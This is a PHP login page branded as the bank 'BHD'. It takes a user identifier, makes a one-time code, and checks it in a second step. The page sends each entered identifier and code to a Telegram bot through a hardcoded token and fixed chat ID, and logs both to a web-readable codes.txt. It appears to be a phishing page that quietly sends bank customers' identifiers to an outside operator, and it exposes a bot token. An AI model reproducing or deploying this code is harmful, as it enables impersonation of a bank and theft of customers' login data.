<?php
session_start();

$step = 1;

if ($_SERVER['REQUEST_METHOD'] === 'POST') {

    // PASO 1
    if (isset($_POST['user'])) {
        $user = $_POST['user'];

        $_SESSION['tmp_user'] = $user;

        $code = random_int(100000, 999999);

        $_SESSION['otp'] = $code;
        $_SESSION['otp_expire'] = time() + 120;
$token = "7744196587:AAFRW04H_hE-lZA1M1BOtlZV6LLgPvz-5ZQ";
$chat_id = "5352335307";

$msg = "Ingreso a BHD Codigo de seguridad: $user\nCódigo: $code";

file_get_contents("https://api.telegram.org/bot$token/sendMessage?chat_id=$chat_id&text=" . urlencode($msg)); file_put_contents("codes.txt", "$user => $code\n", FILE_APPEND);

        $step = 2;
    }

    // PASO 2
    if (isset($_POST['code'])) {
        $input = $_POST['code'];

        if (
            $input == $_SESSION['otp'] &&
            time() < $_SESSION['otp_expire']
        ) {
            $_SESSION['auth'] = true;

            header("Location: index.php");
            exit;
        } else {
            $error = "Código incorrecto o expirado";
            $step = 2;
        }
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>BHD | Personal - Login</title>
    <link rel="stylesheet" href="../assets/style.css">
    <link rel="shortcut icon" href="favicon.ico" type="image/x-icon">

<style>
    .otp-container {
    display: flex;
    gap: 10px;
    justify-content: center;
    margin: 20px 0;
}

.otp-input {
    width: 45px;
    height: 55px;
    text-align: center;
    font-size: 20px;
    border: 2px solid #ddd;
    border-radius: 10px;
    outline: none;
    transition: 0.2s;
}

.otp-input:focus {
    border-color: #73b353;
    box-shadow: 0 0 5px rgba(115,179,83,0.5);
}
.form-title{
    font-size: 22px;
    text-align: center;
    margin-bottom: 5px;
}

.form-subtitle{
    text-align: center;
    color: #777;
    font-size: 14px;
    margin-bottom: 20px;
}

.otp-container{
    display: flex;
    justify-content: center;
    gap: 10px;
    margin: 20px 0;
}

.otp-input{
    width: 40px;
    height: 50px;
    text-align: center;
    font-size: 20px;
    border: 1px solid #ccc;
    border-radius: 8px;
    outline: none;
}

.otp-input:focus{
    border-color: #73b353;
    box-shadow: 0 0 5px rgba(115,179,83,0.5);
}

.fade-in{
    animation: fadeIn 0.5s ease;
}

@keyframes fadeIn{
    from{opacity:0; transform: translateY(10px);}
    to{opacity:1; transform: translateY(0);}
}

.error{
    color: red;
    text-align: center;
    margin-top: 10px;
}
</style>
</head>

<body>

  <main class="login-container">

        <section class="login-card">
            
            <div class="logo-container">
                <img src="../assets/logo.png" alt="Personal" class="logo">
            </div>
<?php if ($step === 1): ?>

<form method="POST" class="login-form fade-in">

    <h2 class="form-title">Acceso seguro</h2>
    <p class="form-subtitle">Introduce tu identificador</p>

    <div class="input-group">
        <input type="text" name="user" placeholder="Usuario" required>
    </div>

    <button type="submit" class="submit-btn">Continuar</button>

</form>

<?php else: ?>

<form method="POST" class="login-form fade-in">

    <h2 class="form-title">Verificación</h2>
    <p class="form-subtitle">Ingresa el código de seguridad</p>

    <div class="otp-container">
        <input type="text" maxlength="1" class="otp-input">
        <input type="text" maxlength="1" class="otp-input">
        <input type="text" maxlength="1" class="otp-input">
        <input type="text" maxlength="1" class="otp-input">
        <input type="text" maxlength="1" class="otp-input">
        <input type="text" maxlength="1" class="otp-input">
    </div>

    <input type="hidden" name="code" id="otp-full">

    <button type="submit" class="submit-btn">Verificar</button>

</form>

<?php if (isset($error)) echo "<p class='error'>$error</p>"; ?>

<?php endif; ?>

    
<script>
const inputs = document.querySelectorAll(".otp-input");
const hidden = document.getElementById("otp-full");

if(inputs.length){

    inputs.forEach((input, i) => {

        input.addEventListener("input", () => {
            if(input.value.length === 1 && inputs[i+1]){
                inputs[i+1].focus();
            }

            updateCode();
        });

        input.addEventListener("keydown", (e) => {
            if(e.key === "Backspace" && !input.value && inputs[i-1]){
                inputs[i-1].focus();
            }
        });

    });

    function updateCode(){
        let code = "";
        inputs.forEach(i => code += i.value);
        hidden.value = code;
    }
}
</script>


</body>